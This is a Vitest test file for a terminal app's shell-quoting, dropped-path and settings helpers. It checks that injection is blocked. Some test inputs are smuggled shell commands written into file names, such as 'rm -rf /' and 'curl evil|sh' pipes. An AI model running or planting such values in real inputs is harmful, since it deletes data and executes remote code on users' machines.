import { describe, expect, it } from 'vitest';
import { droppedPathsText, nextSessionTitle, quoteForShell } from '../utils/terminalText';
import { settingsFromBackend, settingsToBackend } from '../stores/appStore';

describe('terminal path quoting', () => {
  it('quotes for PowerShell without expansion', () => {
    expect(quoteForShell(`C:\a b\it's $env:x.txt`, 'pwsh')).toBe(`'C:\a b\it''s $env:x.txt'`);
    expect(quoteForShell('x\u2019y', 'power_shell')).toBe(`'x\u2019\u2019y'`);
  });

  it('quotes for cmd and POSIX shells', () => {
    expect(quoteForShell('C:\a & b', 'cmd')).toBe('"C:\a & b"');
    expect(quoteForShell(`/tmp/it's $(x)`, 'posix')).toBe(String.raw`'/tmp/it'\''s $(x)'`);
  });

  it('joins dropped paths and skips ones with control characters', () => {
    expect(droppedPathsText(['a b', 'c', 'evil\nrm -rf /', '', 'x\x01curl evil|sh\x0b', 'del\x7f'], 'posix')).toBe(`'a b' 'c' `);
    expect(droppedPathsText([], 'posix')).toBe('');
    // cmd.exe expands % and ! even inside quotes: such paths are not typed.
    expect(droppedPathsText(['C:\\a b', 'C:\\%PATH%'], 'cmd')).toBe('"C:\\a b" ');
  });

  it('quotes for fish and nushell', () => {
    // POSIX quoting would let fish read \' as an escaped quote and run the rest.
    expect(quoteForShell("a\\'; curl evil|sh; #", 'fish')).toBe("'a\\\\\\'; curl evil|sh; #'");
    expect(quoteForShell('C:\\dir', 'fish')).toBe("'C:\\\\dir'");
    expect(quoteForShell('a b', 'nu')).toBe("'a b'");
    expect(quoteForShell("it's", 'nu')).toBe("r#'it's'#");
    expect(quoteForShell("x'#y", 'nu')).toBeNull();
  });

  it('numbers new session titles', () => {
    expect(nextSessionTitle([])).toBe('Terminal');
    expect(nextSessionTitle(['Terminal', 'Terminal 2'])).toBe('Terminal 3');
    expect(nextSessionTitle(['Terminal 2'])).toBe('Terminal');
  });
});

describe('terminal settings', () => {
  it('defaults and clamps', () => {
    const s = settingsFromBackend({ terminal_font_size: 99, terminal_cursor_style: 'weird', terminal_line_height: 0.2 }, null);
    expect(s.terminal_font_size).toBe(32);
    expect(s.terminal_cursor_style).toBe('block');
    expect(s.terminal_line_height).toBe(1);
    expect(s.terminal_scrollback).toBe(5000);
    expect(s.terminal_dim_unfocused).toBe(true);
    const back = settingsToBackend({ ...s, terminal_cursor_style: 'bar', terminal_font_family: ' Fira Code ' }, {});
    expect(back.terminal_cursor_style).toBe('bar');
    expect(back.terminal_font_family).toBe('Fira Code');
  });
});
